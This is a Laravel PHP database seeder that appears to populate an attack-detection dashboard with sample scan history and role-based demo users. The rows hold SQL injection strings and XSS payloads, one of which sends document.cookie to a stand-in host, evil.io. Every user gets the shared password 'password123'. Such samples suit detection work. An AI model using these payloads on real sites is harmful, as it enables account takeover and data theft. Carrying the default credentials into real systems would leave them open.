<?php

namespace Database\Seeders;

use App\Models\User;
use Illuminate\Database\Console\Seeds\WithoutModelEvents;
use Illuminate\Database\Seeder;

class DatabaseSeeder extends Seeder
{
    use WithoutModelEvents;

    /**
     * Seed the application's database.
     */
    public function run(): void
    {
        $samples = [
            [
                'ip_address' => '192.168.1.105',
                'endpoint' => '/api/v1/auth/login',
                'payload' => "SELECT * FROM users WHERE username = 'admin' OR '1'='1' --",
                'attack_type' => 'SQL Injection',
                'prediction' => 1,
                'confidence' => 99.82,
                'action' => 'BLOCKED',
                'created_at' => now()->subMinutes(12),
            ],
            [
                'ip_address' => '10.0.4.52',
                'endpoint' => '/api/v1/comments',
                'payload' => "<script>fetch('http://evil.io/steal?c='+document.cookie)</script>",
                'attack_type' => 'Cross-Site Scripting (XSS)',
                'prediction' => 1,
                'confidence' => 99.64,
                'action' => 'BLOCKED',
                'created_at' => now()->subMinutes(25),
            ],
            [
                'ip_address' => '182.253.110.14',
                'endpoint' => '/api/v1/products/search',
                'payload' => "laptop asus gaming rog zephyrus g14",
                'attack_type' => 'Normal Traffic',
                'prediction' => 0,
                'confidence' => 99.91,
                'action' => 'ALLOWED',
                'created_at' => now()->subMinutes(34),
            ],
            [
                'ip_address' => '45.134.140.2',
                'endpoint' => '/api/v1/users/profile',
                'payload' => "1' UNION SELECT null, username, password FROM users --",
                'attack_type' => 'SQL Injection',
                'prediction' => 1,
                'confidence' => 99.45,
                'action' => 'BLOCKED',
                'created_at' => now()->subMinutes(58),
            ],
            [
                'ip_address' => '192.168.1.44',
                'endpoint' => '/api/v1/catalog',
                'payload' => "category=electronics&sort=price_asc&page=3",
                'attack_type' => 'Normal Traffic',
                'prediction' => 0,
                'confidence' => 99.78,
                'action' => 'ALLOWED',
                'created_at' => now()->subHours(1)->subMinutes(15),
            ],
            [
                'ip_address' => '103.111.82.9',
                'endpoint' => '/api/v1/feedback',
                'payload' => "<img src='x' onerror='alert(\"XSS Attack\")'>",
                'attack_type' => 'Cross-Site Scripting (XSS)',
                'prediction' => 1,
                'confidence' => 99.15,
                'action' => 'BLOCKED',
                'created_at' => now()->subHours(2)->subMinutes(4),
            ],
            [
                'ip_address' => '172.16.0.8',
                'endpoint' => '/api/v1/order/checkout',
                'payload' => "order_id=98214&payment_method=qris&amount=150000",
                'attack_type' => 'Normal Traffic',
                'prediction' => 0,
                'confidence' => 99.85,
                'action' => 'ALLOWED',
                'created_at' => now()->subHours(3)->subMinutes(20),
            ],
            [
                'ip_address' => '194.26.29.112',
                'endpoint' => '/api/v1/search',
                'payload' => "admin' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT database()), 0x3a, FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) y) --",
                'attack_type' => 'SQL Injection',
                'prediction' => 1,
                'confidence' => 99.94,
                'action' => 'BLOCKED',
                'created_at' => now()->subHours(4)->subMinutes(45),
            ],
            [
                'ip_address' => '114.122.50.72',
                'endpoint' => '/api/v1/articles',
                'payload' => "Artificial Intelligence for Cybersecurity Threat Hunting 2026",
                'attack_type' => 'Normal Traffic',
                'prediction' => 0,
                'confidence' => 99.90,
                'action' => 'ALLOWED',
                'created_at' => now()->subHours(6)->subMinutes(10),
            ],
            [
                'ip_address' => '91.240.118.230',
                'endpoint' => '/api/v1/profile/avatar',
                'payload' => "<svg/onload=alert('Persistent_XSS_Payload')>",
                'attack_type' => 'Cross-Site Scripting (XSS)',
                'prediction' => 1,
                'confidence' => 98.70,
                'action' => 'BLOCKED',
                'created_at' => now()->subHours(8)->subMinutes(30),
            ],
        ];

        foreach ($samples as $s) {
            \App\Models\ScanHistory::create($s);
        }

        // Seed Users for Role-Based Access Control (RBAC)
        $users = [
            [
                'name' => 'Irfan Iswandi',
                'email' => 'admin@jagain.id',
                'password' => bcrypt('password123'),
                'role' => 'admin',
                'status' => 'active',
                'last_login_at' => now()->subMinutes(5),
            ],
            [
                'name' => 'Sarah Oktaviani',
                'email' => 'analyst@jagain.id',
                'password' => bcrypt('password123'),
                'role' => 'analyst',
                'status' => 'active',
                'last_login_at' => now()->subHours(2),
            ],
            [
                'name' => 'Budi Pratama',
                'email' => 'developer@jagain.id',
                'password' => bcrypt('password123'),
                'role' => 'developer',
                'status' => 'active',
                'last_login_at' => now()->subHours(6),
            ],
            [
                'name' => 'Prof. Hendra',
                'email' => 'auditor@jagain.id',
                'password' => bcrypt('password123'),
                'role' => 'auditor',
                'status' => 'active',
                'last_login_at' => now()->subDays(1),
            ],
        ];

        foreach ($users as $u) {
            \App\Models\User::create($u);
        }
    }
}
